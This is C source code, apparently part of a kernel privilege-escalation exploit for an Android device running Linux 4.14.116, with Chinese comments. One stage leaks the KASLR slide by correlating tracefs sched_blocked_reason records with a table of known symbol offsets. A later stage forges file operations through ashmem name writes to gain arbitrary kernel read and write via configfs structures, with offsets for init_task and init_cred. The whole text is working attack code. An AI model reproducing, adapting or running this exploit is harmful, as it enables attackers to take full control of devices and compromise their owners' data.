/* ===================== 阶段 1：tracefs raw 记录泄漏 KASLR slide ===================== */
#define SLIDE_LINK_BASE  0xffffff8008080000ULL
#define SLIDE_IMAGE_ETEXT 0x1e10000ULL
#define SLIDE_LIMIT      (128ULL << 30)
#define SLIDE_ALIGN      (2ULL << 20)
#define TRACEFS          "/sys/kernel/debug/tracing"

/* 相对 _text 的偏移（4.14.116，见 target_pack.h） */
#define OFF_ASHMEM_MISC_FOPS    0x02e65978ULL  /* &ashmem_misc.fops (= ashmem_misc+0x10) */
#define OFF_ASHMEM_FOPS         0x01f4ad68ULL
#define OFF_CONFIGFS_READ_FILE  0x01ddd384ULL  /* thunk */
#define OFF_CONFIGFS_WRITE_BIN  0x01dde4e8ULL  /* thunk */
#define OFF_ASHMEM_IOCTL        0x01dd20f4ULL  /* thunk */
#define OFF_ASHMEM_MMAP         0x01dd2334ULL  /* thunk */
#define OFF_ASHMEM_OPEN         0x01ddee48ULL  /* thunk */
#define OFF_ASHMEM_RELEASE      0x01ddee4cULL  /* thunk */
#define OFF_LINUX_BANNER        0x01e216b1ULL
#define OFF_INIT_TASK           0x02d2b580ULL
#define OFF_INIT_CRED           0x02d3cd48ULL

static uint64_t g_slide, g_text;

struct s_gp {
  char name[80];
  unsigned long long key;
  unsigned long off;
  int pid;
  unsigned long long delay;
  int used;
};
struct s_rr { int pid; unsigned long long caller; unsigned long long delay; };

static const struct { const char *name; unsigned long off; } slide_known[] = {
  {"worker_thread", 0x11e89c},
  {"rcu_gp_kthread", 0x1df024},
  {"wait_on_page_bit", 0x2e7bf0},
  {"SyS_mprotect", 0x364430},
  {"SyS_madvise", 0x3722e0},
  {"blk_execute_rq", 0x7b4f94},
  {"kbase_instr_hwcnt_wait_for_dump", 0xb41d2c},
  {"kbase_pm_protected_mode_disable", 0xb491c4},
  {"pm_schedule_suspend", 0xb6ee5c},
  {"rpm_resume", 0xb704d0},
  {"i2c_dw_xfer", 0xbdd858},
  {"binder_alloc_new_buf", 0x11066e8},
  {"hisi_adc_send_wait", 0x11f0fb0},
  {"hisi_mbox_task_send_sync", 0x11f1e78},
  {"hrtimer_nanosleep", 0x1f07cc},
  {"SyS_nanosleep", 0x1f08d8},
  {"pipe_read", 0x3d3194},
};
#define SLIDE_NKNOW ((int)(sizeof(slide_known) / sizeof(slide_known[0])))

static int tr_write(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return -1;
  ssize_t r = write(fd, s, strlen(s));
  close(fd);
  return r < 0 ? -1 : 0;
}

static char *tr_slurp(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
  if (fd < 0) return NULL;
  size_t cap = 1 << 16, len = 0;
  char *buf = malloc(cap);
  if (!buf) { close(fd); return NULL; }
  for (;;) {
    if (len + 4096 > cap) {
      if (cap > (8u << 20)) break;
      cap *= 2;
      char *nb = realloc(buf, cap);
      if (!nb) break;
      buf = nb;
    }
    ssize_t n = read(fd, buf + len, cap - len - 1);
    if (n <= 0) break;
    len += (size_t)n;
  }
  close(fd);
  buf[len] = 0;
  if (out_len) *out_len = len;
  return buf;
}

static int slide_parse_text(char *text, struct s_gp *gp, int maxgp) {
  int n = 0;
  char *save = NULL;
  for (char *line = strtok_r(text, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
    char *p = strstr(line, "sched_blocked_reason: pid=");
    if (!p) continue;
    int pid = 0, iowait = 0;
    char name[80] = {0};
    unsigned long off = 0, size = 0;
    unsigned long long delay = 0;
    if (sscanf(p, "sched_blocked_reason: pid=%d iowait=%d caller=%79[^+]+0x%lx/%lx delay=%llu",
               &pid, &iowait, name, &off, &size, &delay) != 6)
      continue;
    if (n >= maxgp) break;
    memset(&gp[n], 0, sizeof(gp[n]));
    gp[n].pid = pid; gp[n].off = off; gp[n].delay = delay;
    snprintf(gp[n].name, sizeof(gp[n].name), "%s", name);
    n++;
  }
  return n;
}

static int leak_slide(uint64_t *out_slide) {
  static struct s_gp gp[2048];
  static struct s_rr rr[4096];
  for (int round = 0; round < 4; round++) {
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/trace", "\n");
    if (tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "1\n") < 0) {
      LOG("[-] slide: cannot enable sched_blocked_reason errno=%d", errno);
      return 0;
    }
    tr_write(TRACEFS "/tracing_on", "1\n");
    usleep(400 * 1000);
    tr_write(TRACEFS "/tracing_on", "0\n");
    tr_write(TRACEFS "/events/sched/sched_blocked_reason/enable", "0\n");

    size_t tlen = 0;
    char *text = tr_slurp(TRACEFS "/trace", &tlen);
    int ngp = text ? slide_parse_text(text, gp, 2048) : 0;
    free(text);

    int nrr = 0;
    for (int c = 0; c < 16; c++) {
      char path[256];
      snprintf(path, sizeof(path), TRACEFS "/per_cpu/cpu%d/trace_pipe_raw", c);
      size_t len = 0;
      char *buf = tr_slurp(path, &len);
      if (!buf) continue;
      size_t i = 0;
      while (i + 44 <= len && nrr < 4096) {
        unsigned short t = (unsigned char)buf[i] | ((unsigned char)buf[i + 1] << 8);
        if (t == 51 && (unsigned char)buf[i + 2] < 0x40) {
          int pid; unsigned long long caller, delay;
          memcpy(&pid, buf + i + 8, 4);
          memcpy(&caller, buf + i + 16, 8);
          memcpy(&delay, buf + i + 32, 8);
          if (caller >= 0xffffff8000000000ULL && pid > 0 && pid < (1 << 22)) {
            rr[nrr].pid = pid; rr[nrr].caller = caller; rr[nrr].delay = delay;
            nrr++;
            i += 44;
            continue;
          }
        }
        i++;
      }
      free(buf);
    }
    LOG("[*] slide round %d: text=%d raw=%d", round, ngp, nrr);
    if (ngp < 1 || nrr < 1) continue;

    int matched = 0;
    for (int i = 0; i < ngp; i++) {
      for (int j = 0; j < nrr; j++) {
        if (rr[j].pid == gp[i].pid && (rr[j].delay >> 10) == gp[i].delay) {
          gp[i].key = rr[j].caller - gp[i].off;
          matched++;
          rr[j].pid = -1;
          break;
        }
      }
    }
    int good = 0;
    for (int i = 0; i < ngp; i++) {
      if (!gp[i].key) continue;
      int ok = 1;
      for (int j = i + 1; j < ngp; j++)
        if (gp[j].key && strcmp(gp[j].name, gp[i].name) == 0 && gp[j].key != gp[i].key) { ok = 0; break; }
      if (ok) { gp[i].used = 1; good++; }
    }
    unsigned long long best_slide = 0; long long best_val = -1;
    int best_score = 0, best_kok = 0, best_kbad = 0;
    for (unsigned long long sl = 0; sl < SLIDE_LIMIT; sl += SLIDE_ALIGN) {
      int score = 0, kok = 0, kbad = 0;
      for (int i = 0; i < ngp; i++) {
        if (!gp[i].used) continue;
        unsigned long long sym = gp[i].key - SLIDE_LINK_BASE - sl;
        if (!(sym >= 0x1000 && sym < SLIDE_IMAGE_ETEXT && (sym & 3) == 0)) continue;
        score++;
        for (int k = 0; k < SLIDE_NKNOW; k++) {
          if (strcmp(slide_known[k].name, gp[i].name) == 0) {
            if (slide_known[k].off == sym) kok++; else kbad++;
            break;
          }
        }
      }
      long long val = -(long long)kbad * 100000000LL + (long long)kok * 100000LL + score;
      if (val > best_val) { best_val = val; best_slide = sl; best_score = score; best_kok = kok; best_kbad = kbad; }
    }
    LOG("[*] slide: matched=%d valid=%d cand=%llx score=%d kok=%d kbad=%d",
        matched, good, best_slide, best_score, best_kok, best_kbad);
    if (best_kok >= 1 && best_kbad == 0 && best_score >= 3) {
      *out_slide = best_slide;
      return 1;
    }
    tr_write(TRACEFS "/trace", "\n");
  }
  return 0;
}

/* ===================== 阶段 5：fake fops 劫持 + configfs kRead/kWrite ===================== */
static int g_rwfd = -1;

#define ASH_PREFIX_LEN 11
#define CFG_PAGE_OFF        0x10
#define CFG_MUTEX_OFF       0x20
#define CFG_NEEDS_FILL_OFF  0x60
#define CFG_WRITE_FLAG_OFF  0x64
#define CFG_READ_FLAG_OFF   0x65
#define CFG_BIN_BUFFER_OFF  0x68
#define CFG_BIN_SIZE_OFF    0x70
#define CFG_CB_MAX_OFF      0x74
#define CFG_BIN_WINDOW      0x02020202U
#define ASHMEM_SET_NAME     0x41007701UL

static void cfg_put64(unsigned char *b, size_t asma_off, uint64_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 8);
}
static void cfg_put32(unsigned char *b, size_t asma_off, uint32_t v) {
  memcpy(b + asma_off - ASH_PREFIX_LEN, &v, 4);
}

static int cfg_init_blob(unsigned char *blob) {
  memset(blob, 1, 128);
  memset(blob + (CFG_MUTEX_OFF - ASH_PREFIX_LEN), 0, CFG_NEEDS_FILL_OFF - CFG_MUTEX_OFF);
  return 0;
}

/* SET_NAME 按 C 字符串拷贝（遇 0 截断）；先整段用 1 填零位，再从高到低逐位补 0 */
static int cfg_set_name_blob(int fd, const unsigned char *blob, size_t len) {
  unsigned char name[256];
  for (size_t i = 0; i < len; i++) name[i] = blob[i] ? blob[i] : 1;
  name[len] = 0;
  if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] != 0) continue;
    for (size_t j = 0; j + 1 < i; j++) name[j] = blob[j] ? blob[j] : 1;
    name[i - 1] = 0;
    if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return -1;
  }
  return 0;
}

static int cfg_window(uintptr_t target, uintptr_t *base, off_t *pos) {
  uintptr_t selected = target & ~(uintptr_t)0xffffffUL;
  if (((selected >> 24) & 0xff) == 0) {
    if (selected < 0x1000000UL) return -1;
    selected -= 0x1000000UL;
  }
  if (!selected) return -1;
  if (target < selected || target - selected >= (uintptr_t)CFG_BIN_WINDOW) return -1;
  *base = selected;
  *pos = (off_t)(target - selected);
  return 0;
}

static ssize_t noh_kread(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  cfg_put64(blob, CFG_PAGE_OFF, base);
  cfg_put32(blob, CFG_NEEDS_FILL_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pread(fd, data, len, pos);
}

static ssize_t noh_kwrite(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  uintptr_t base; off_t pos;
  if (cfg_window(target, &base, &pos)) { errno = E2BIG; return -1; }
  if ((uint64_t)pos + len > CFG_BIN_WINDOW) { errno = E2BIG; return -1; }
  cfg_init_blob(blob);
  blob[CFG_WRITE_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  blob[CFG_READ_FLAG_OFF - ASH_PREFIX_LEN] = 0;
  cfg_put64(blob, CFG_BIN_BUFFER_OFF, base);
  cfg_put32(blob, CFG_BIN_SIZE_OFF, CFG_BIN_WINDOW);
  cfg_put32(blob, CFG_CB_MAX_OFF, 0);
  if (cfg_set_name_blob(fd, blob, sizeof(blob)) != 0) return -1;
  return pwrite(fd, data, len, pos);
}

